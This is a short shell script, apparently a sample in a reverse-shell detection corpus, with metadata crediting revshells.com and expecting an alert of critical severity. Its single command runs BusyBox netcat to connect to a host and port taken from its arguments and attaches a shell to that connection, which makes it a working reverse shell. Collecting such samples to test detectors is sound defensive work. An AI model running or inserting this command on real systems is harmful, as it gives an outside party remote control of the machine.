#!/bin/sh
# @file busybox-nc-e.sh
# @brief The netcat of busybox connects and becomes sh on the connection.
# @author Santiago Caicedo
#
# source: revshells.com, BusyBox nc -e
# mode: reverse-tcp
# needs: busybox
# expect: alert
# severity: critical

exec busybox nc "$1" "$2" -e sh
